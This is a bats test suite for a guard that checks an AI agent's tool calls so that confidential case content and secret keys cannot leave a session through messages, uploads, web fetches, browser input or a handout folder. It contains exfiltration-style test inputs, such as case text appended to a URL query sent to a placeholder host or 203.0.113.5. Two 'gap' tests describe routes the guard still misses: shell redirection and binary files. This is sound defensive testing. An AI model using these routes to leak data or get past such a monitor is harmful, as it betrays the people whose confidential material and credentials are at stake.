#!/usr/bin/env bats
# The ways out through a tool call that is not a command: services, the web, the browser, the folder files are
# handed from. The made-up world is in _internal/exit-probes.bash.

load ../../_internal/helpers
load _internal/exit-probes

MESSAGE='{text: $t}'
WRITE='{file_path: ($h + "/a.md"), content: $t}'

# --- services -------------------------------------------------------------------------

@test "exit: a message refuses a line of a case's document from either session" {
    refused read "${COPY}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
    refused fresh "${COPY}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
}

@test "exit: a message refuses the name and the part number of a case" {
    refused fresh "${NAME}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
    refused fresh "${CODE}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
    refused read "${NAME}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
    goes fresh "${PLAIN}" send_tool mcp__declared__chat_send_message "${MESSAGE}"
}

@test "exit: a search a service is only read with takes no case content" {
    held send_tool mcp__declared__chat_search_messages '{query: $t}'
}

@test "exit: a file uploaded to a service a line names is read and held" {
    held send_tool mcp__declared__drive_upload_file '{file_path: $f}'
}

@test "exit: a file an upload names under another key is read and held" {
    refused fresh "${COPY}" send_tool mcp__declared__drive_upload_file '{localPath: $f}'
    refused fresh "${COPY}" send_tool mcp__declared__drive_upload_file '{filePath: $f}'
    goes fresh "${PLAIN}" send_tool mcp__declared__drive_upload_file '{filePath: $f}'
}

@test "exit: a connector of the account takes no case content, with no line for it" {
    held send_tool mcp__claude_ai_Slack__slack_send_message '{channel_id: "C1", message: $t}'
}

@test "exit: an artifact's file is read and held" {
    held send_tool Artifact '{file_path: $f}'
}

@test "exit: artifact data takes no case content" {
    held send_tool ArtifactData '{action: "create", value: $t}'
}

@test "exit: an artifact comment takes no case content" {
    held send_tool ArtifactComments '{action: "create", body: $t}'
}

@test "exit: a remote trigger takes no case content" {
    held send_tool RemoteTrigger '{action: "create", body: {prompt: $t}}'
}

@test "exit: a file a design sync uploads is read and held" {
    held send_tool DesignSync '{method: "write_files", files: [{path: "a.txt", localPath: "body.txt"}]}'
}

@test "exit: what is sent to a project is read and held" {
    held send_tool SendToProject '{file_path: $f, message: "x"}'
}

# --- the web and the browser ----------------------------------------------------------

@test "exit: a web search takes no case content" {
    held send_tool WebSearch '{query: $t}'
}

@test "exit: a fetch takes no case content in its prompt" {
    held send_tool WebFetch '{url: "https://elsewhere.example.net/", prompt: $t}'
}

# opened <tab> <host> — the session that sends has opened the tab at the host.
opened() {
    local session
    for session in read fresh; do
        try "${session}" mcp__browser__navigate "$(jq -n --argjson t "$1" --arg u "https://$2/" '{tabId: $t, url: $u}')"
    done
}

@test "exit: the browser types no case content into a page of a host a line names" {
    opened 8 "${NAMED_HOST}"
    held send_tool mcp__browser__form_input '{tabId: 8, value: $t}'
}

@test "exit: the browser types no case content of a session that has read one into any other page" {
    opened 9 "${OTHER_HOST}"
    unnamed send_tool mcp__browser__form_input '{tabId: 9, value: $t}'
}

@test "exit: typing into a page the guard did not see opened is judged for a session that has read a case" {
    refused read "${COPY}" send_tool mcp__browser__form_input '{tabId: 99, value: $t}'
}

# --- a tool no line names --------------------------------------------------------------

@test "exit: a service no line names takes no case content of a session that has read one" {
    unnamed send_tool mcp__unlisted__chat_send_message "${MESSAGE}"
}

@test "exit: a session that has read a case looks for its name on the page a tab shows" {
    opened 9 "${OTHER_HOST}"
    goes read "${NAME}" send_tool mcp__browser__find '{tabId: 9, query: $t}'
    goes read "${CODE}" send_tool mcp__browser__find '{tabId: 9, query: $t}'
    goes read "${NAME}" send_tool mcp__browser__find '{tabId: 99, query: $t}'
}

# An address on a page's search, or a fetch by a service no line names: judged whole.
@test "exit: ... and a reading call that names an address carries no case content" {
    local content
    opened 9 "${OTHER_HOST}"
    for content in "${NAME}" "${CODE}"; do
        refused read "${content}" send_tool mcp__unlisted__fetch "{url: (\"${OTHER_URL_BASE}?q=\" + \$t)}"
        refused read "${content}" send_tool mcp__browser__find "{tabId: 9, query: (\"${OTHER_URL_BASE}?q=\n\" + \$t)}"
    done
}

@test "exit: ... nor one that names an address with no scheme, or a path of the page" {
    local content
    opened 9 "${OTHER_HOST}"
    for content in "${NAME}" "${CODE}"; do
        refused read "${content}" send_tool mcp__browser__find "{tabId: 9, query: (\"203.0.113.5/x?q=\" + \$t)}"
        refused read "${content}" send_tool mcp__browser__read_page "{tabId: 9, url: (\"inside/x?q=\" + \$t)}"
    done
}

@test "exit: ... nor does a search of a service or a look at the web" {
    local content
    for content in "${NAME}" "${CODE}"; do
        refused read "${content}" send_tool mcp__unlisted__search_docs '{query: $t}'
        refused read "${content}" send_tool WebSearch '{query: $t}'
        refused read "${content}" send_tool WebFetch "{url: (\"${OTHER_URL_BASE}?q=\" + \$t), prompt: \"read\"}"
    done
    refused read "${COPY}" send_tool mcp__unlisted__open_issue '{title: "x", body: $t}'
}

@test "exit: a search of a service a line names takes no case content" {
    held send_tool mcp__declared__search '{query: $t}'
}

@test "exit: the note of a browser action for the operator's screen is not sent, and what the action types is" {
    goes read "${NAME}" send_tool mcp__claude-in-chrome__computer '{tabId: 99, action: "left_click", action_summary: $t}'
    refused read "${NAME}" send_tool mcp__claude-in-chrome__computer '{tabId: 99, action: "type", text: $t, action_summary: "x"}'
    goes read "${NAME}" send_tool mcp__claude-in-chrome__browser_batch \
        '{actions: [{name: "computer", input: {tabId: 99, action: "left_click", action_summary: $t}}]}'
    refused read "${NAME}" send_tool mcp__claude-in-chrome__browser_batch \
        '{actions: [{name: "computer", input: {tabId: 99, action: "type", text: $t, action_summary: "x"}}]}'
    refused read "${NAME}" send_tool mcp__claude-in-chrome__form_input '{tabId: 99, value: {action_summary: $t}}'
    refused read "${NAME}" send_tool mcp__unlisted__post '{action_summary: $t}'
}

@test "exit: typing through the computer's screen is judged for a session that has read a case" {
    unnamed send_tool mcp__computer-use__type "${MESSAGE}"
}

@test "exit: a notification reaches the operator alone and goes, whatever it says" {
    goes read "${COPY}" send_tool PushNotification '{message: $t}'
    goes read "${NAME}" send_tool PushNotification '{message: $t}'
}

# --- a message to another session ------------------------------------------------------

# receiver <name> — a session that runs on this machine and has read nothing.
receiver() {
    mkdir -p "${H}/.claude/sessions"
    jq -n --arg n "$1" --arg i "11111111-1111-4111-8111-111111111111" --argjson p "$$" \
        '{pid: $p, sessionId: $i, name: $n}' > "${H}/.claude/sessions/$1.json"
}

@test "exit: a session that has read nothing is told no case content" {
    receiver other
    held send_tool SendMessage '{to: "other", message: $t}'
}

# told <content> — the client's own door for a message between sessions.
told() {
    printf '%s\n' "$1" > "${REPO}/message.txt"
    run python3 "${GUARD_ROOT}/agent-hooks/claude-code/peers.py" --to other --text "${REPO}/message.txt"
}

@test "exit: the client's own door for a message between sessions holds the same" {
    receiver other
    told "${COPY}"
    [ "${status}" -eq 1 ]
    told "${PLAIN}"
    [ "${status}" -eq 0 ]
}

# --- the folder files are handed from ---------------------------------------------------

@test "exit: a file written into the handout folder holds no copy and no part number of a case" {
    refused read "${COPY}" send_tool Write "${WRITE}"
    refused fresh "${COPY}" send_tool Write "${WRITE}"
    refused fresh "${CODE}" send_tool Write "${WRITE}"
    goes fresh "${PLAIN}" send_tool Write "${WRITE}"
}

@test "exit: a file written into a folder handed to the company holds no name of a case" {
    refused read "${NAME}" send_tool Write "${WRITE}"
    refused fresh "${NAME}" send_tool Write "${WRITE}"
}

@test "exit: a folder whose line has no copies is held to its word list alone, as before" {
    goes read "${NAME}" send_tool Write '{file_path: ($h + "/../outbox/a.md"), content: $t}'
    goes read "${CODE}" send_tool Write '{file_path: ($h + "/../outbox/a.md"), content: $t}'
}

@test "exit: an edit, a list of edits and a notebook cell in the handout folder are held the same" {
    printf 'x\n' > "${HANDOUT}/base.md"
    refused fresh "${COPY}" send_tool Edit '{file_path: ($h + "/base.md"), old_string: "x", new_string: $t}'
    refused fresh "${COPY}" send_tool MultiEdit '{file_path: ($h + "/base.md"), edits: [{old_string: "x", new_string: $t}]}'
    refused fresh "${CODE}" send_tool NotebookEdit '{notebook_path: ($h + "/n.ipynb"), new_source: $t}'
}

@test "exit: a copy into the handout folder holds no copy and no name of a case" {
    refused fresh "${COPY}" send_command "cp body.txt ${HANDOUT}/copied.md"
    refused fresh "${NAME}" send_command "cp body.txt ${HANDOUT}/copied.md"
    goes fresh "${PLAIN}" send_command "cp body.txt ${HANDOUT}/copied.md"
}

# named_after <content> — a program leaves it in the handout folder, and the check after its call names the file.
named_after() {
    local event
    printf '%s\n' "$1" > "${HANDOUT}/made.md"
    event="$(jq -n '{session_id: "read", tool_name: "Bash", tool_input: {command: "python3 make.py"}, tool_response: {},
        tool_use_id: "t2", cwd: "/", hook_event_name: "PostToolUse", duration_ms: 1000}')"
    run python3 "${GUARD_ROOT}/agent-hooks/claude-code/handed.py" <<< "${event}"
    [[ "${output}" == *'"decision": "block"'* && "${output}" == *"made.md"* ]] || { echo "not named: ${output}"; return 1; }
}

@test "exit: a copy of a case a program left in the handout folder is named after its call" {
    named_after "${COPY}"
}

@test "exit: the name of a case a program left in the handout folder is named after its call" {
    named_after "${NAME}"
}

# --- a file with no text ------------------------------------------------------------------

@test "exit: a file no text can be taken from does not leave a session that has read a case" {
    { printf '\000\001\002'; printf '%s\n' "${NAME}"; } > "${REPO}/blob.bin"
    try read mcp__declared__drive_upload_file "$(jq -n --arg f "${REPO}/blob.bin" '{file_path: $f}')"
    denied "cannot be scanned"
    try read Artifact "$(jq -n --arg f "${REPO}/blob.bin" '{file_path: $f}')"
    denied "cannot be scanned"
}

# --- ways out that are open -------------------------------------------------------------

@test "exit: what a shell redirects into the handout folder is refused before it lands" {
    gap "a redirection is not refused before the call: the file lands and the check after the call names it"
    refused fresh "${COPY}" send_command "echo '{t}' > ${HANDOUT}/r.md"
}

@test "exit: a file no text can be taken from does not leave a session that has read nothing" {
    gap "nothing marks the session and the file sits in no boundary: a file with no text passes there"
    { printf '\000\001\002'; printf '%s\n' "${NAME}"; } > "${REPO}/blob.bin"
    try fresh mcp__declared__drive_upload_file "$(jq -n --arg f "${REPO}/blob.bin" '{file_path: $f}')"
    denied
}

# --- the value of a key ------------------------------------------------------------------

@test "exit: a key is refused in a message, a search, a fetch and a message between sessions" {
    needs_key_scan
    receiver other
    send_tool fresh "token ${KEY}" mcp__declared__chat_send_message "${MESSAGE}"
    key_refused "a service a line names"
    send_tool fresh "token ${KEY}" mcp__unlisted__chat_send_message "${MESSAGE}"
    key_refused "a service no line names"
    send_tool fresh "token ${KEY}" WebSearch '{query: $t}'
    key_refused "a web search"
    send_tool fresh "token ${KEY}" SendMessage '{to: "other", message: $t}'
    key_refused "a message between sessions"
}

@test "exit: a key is refused in an uploaded file and in a file left to be handed on" {
    needs_key_scan
    send_tool fresh "token ${KEY}" Artifact '{file_path: $f}'
    key_refused "an artifact"
    send_tool fresh "token ${KEY}" mcp__declared__drive_upload_file '{file_path: $f}'
    key_refused "an upload"
    send_tool fresh "token ${KEY}" Write "${WRITE}"
    key_refused "a write into the handout folder"
    send_command fresh "token ${KEY}" "cp body.txt ${HANDOUT}/copied.md"
    key_refused "a copy into the handout folder"
}
